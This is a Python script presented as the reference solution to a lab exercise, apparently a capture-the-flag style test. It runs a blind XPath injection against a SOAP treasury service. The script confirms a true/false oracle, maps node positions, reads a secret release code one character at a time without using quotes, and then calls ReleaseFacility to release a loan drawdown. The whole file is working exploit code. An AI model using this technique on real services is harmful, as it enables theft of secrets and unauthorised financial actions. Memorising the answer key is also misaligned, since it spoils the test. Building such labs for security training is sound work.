#!/usr/bin/env python3
"""SOAP-VH-04 · Facility finder: no quotes and JAXP's expression limits. Reference solution.

Reads the per-reset release code of the pending drawdown on facility TLB-2026-02 through TreasuryServices
FindFacility, which answers only a count, then releases the drawdown with ReleaseFacility.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

USER = "jordan.reyes"
FACILITY = "TLB-2026-02"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "SOAP-VH-04", **fields}))
    sys.exit(0 if ok else 1)


def esc(text):
    return text.replace("&", "&amp;").replace("<", "&lt;")


class Treasury:
    def __init__(self, base, password):
        self.base = base.rstrip("/")
        self.requests = 0
        body = (f"<tokenRequest><username>{USER}</username><password>{esc(password)}</password>"
                "<name>facility check</name></tokenRequest>").encode()
        status, text = self.http("/api/auth/token", body, {"Content-Type": "application/xml"})
        token = re.search(r'token="([^"]+)"', text)
        if status != 200 or not token:
            finish(False, reason=f"could not get an API token for {USER} (HTTP {status})")
        self.token = token.group(1)
        # The service description gives the namespace, the SOAPActions and an example counterparty number.
        status, wsdl = self.http("/soap/TreasuryServices?wsdl")
        if status != 200:
            finish(False, reason=f"no service description (HTTP {status})")
        self.ns = re.search(r'targetNamespace="([^"]+)"', wsdl).group(1)
        self.actions = {name: action for action, name in re.findall(r'soapAction="([^"#]+#(\w+))"', wsdl)}
        self.example = re.search(r"for example (\d{5})", wsdl).group(1)
        self.max_length = int(re.search(r'<xsd:maxLength value="(\d+)"', wsdl).group(1))
        # ReleaseCode: <xsd:pattern value="[A-HJ-NP-Z2-9]{10}"/>, the characters a code is made of.
        ranges, length = re.search(r'<xsd:pattern value="\[([^\]"]+)\]\{(\d+)\}"/>', wsdl).groups()
        self.alphabet = "".join(chr(c) for a, b in re.findall(r"(.)-(.)", ranges) for c in range(ord(a), ord(b) + 1))
        self.code_length = int(length)

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def call(self, operation, fields):
        inner = "".join(f"<trs:{k}>{esc(v)}</trs:{k}>" for k, v in fields.items())
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Body>'
                    f'<trs:{operation} xmlns:trs="{self.ns}">{inner}</trs:{operation}></soap:Body></soap:Envelope>')
        return self.http("/soap/TreasuryServices", envelope.encode(),
                         {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{self.actions[operation]}"',
                          "Authorization": f"Bearer {self.token}"})[1]

    def matches(self, lender):
        """The count FindFacility returns, or None for a fault."""
        assert len(lender) <= self.max_length, lender
        found = re.search(r"<trs:matches>(\d+)</trs:matches>", self.call("FindFacility", {"lender": lender}))
        return int(found.group(1)) if found else None


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    t = Treasury(args.url, args.password)

    # 1. Normal use, then the numeric context: the counterparty number is not quoted.
    normal = t.matches(t.example)
    log(f"FindFacility({t.example}) = {normal}")
    true, false = t.matches("0 or 1=1"), t.matches("0 or 1=2")
    log(f"'0 or 1=1' = {true}, '0 or 1=2' = {false}")
    if true is None or false is None or true == false:
        finish(False, reason="FindFacility does not evaluate the value as XPath (no oracle): the injection is "
                             "blocked", requests=t.requests)

    # 2. The quirk: JAXP's group limit, counted over the copies of the value in the expression.
    log(f"two groups: {t.matches('0 or ((1=1))')}, three groups: {t.matches('0 or (((1=1)))')} (None = fault)")

    alphabet = t.alphabet
    log(f"release codes: {t.code_length} characters of {alphabet}")

    # 3. Map the facility by position (names do not fit in 64 characters). The predicate's context is each
    #    facility: find the attribute that holds a 10-character value on exactly one facility (the pending code),
    #    and the 32-character attribute next to the facilities (the release scheme's alphabet, ending in 2..9).
    code_path = None
    for child in range(1, 6):
        for attr in range(1, 9):
            if t.matches(f"0 or string-length(*[{child}]/@*[{attr}])={t.code_length}") == 1:
                code_path = f"*[{child}]/@*[{attr}]"
                break
        if code_path:
            break
    alphabet_path = None
    for sibling in range(1, 4):
        for attr in range(1, 6):
            path = f"../*[{sibling}]/@*[{attr}]"
            if t.matches(f"0 or string-length({path})={len(alphabet)}") \
                    and t.matches(f"0 or substring({path},{len(alphabet) - 7},1)=2") \
                    and t.matches(f"0 or substring({path},{len(alphabet)},1)=9"):
                alphabet_path = path
                break
        if alphabet_path:
            break
    log(f"pending code at {code_path}, alphabet at {alphabet_path}")
    if not code_path or not alphabet_path:
        finish(False, reason="could not map the drawdown code or the alphabet", requests=t.requests)

    # 4. Read the code one character at a time: literals come from the alphabet node, so no quotes are needed.
    code = ""
    for i in range(1, t.code_length + 1):
        for k in range(1, len(alphabet) + 1):
            if t.matches(f"0 or substring({code_path},{i},1)=substring({alphabet_path},{k},1)") == 1:
                code += alphabet[k - 1]
                break
        else:
            finish(False, reason=f"character {i} not found", requests=t.requests)
        log(f"code so far: {code}")

    # 5. Release the drawdown with it.
    answer = t.call("ReleaseFacility", {"facilityId": FACILITY, "releaseCode": code})
    if "<trs:status>released</trs:status>" not in answer:
        fault = re.search(r"<faultstring>(.*?)</faultstring>", answer)
        finish(False, reason="ReleaseFacility refused the code: " + (fault.group(1) if fault else answer[:200]),
               release_code=code, requests=t.requests)
    drawdown = re.search(r"<trs:drawdownId>([^<]+)</trs:drawdownId>", answer).group(1)
    finish(True, facility=FACILITY, drawdown=drawdown, release_code=code, requests=t.requests)


if __name__ == "__main__":
    main()
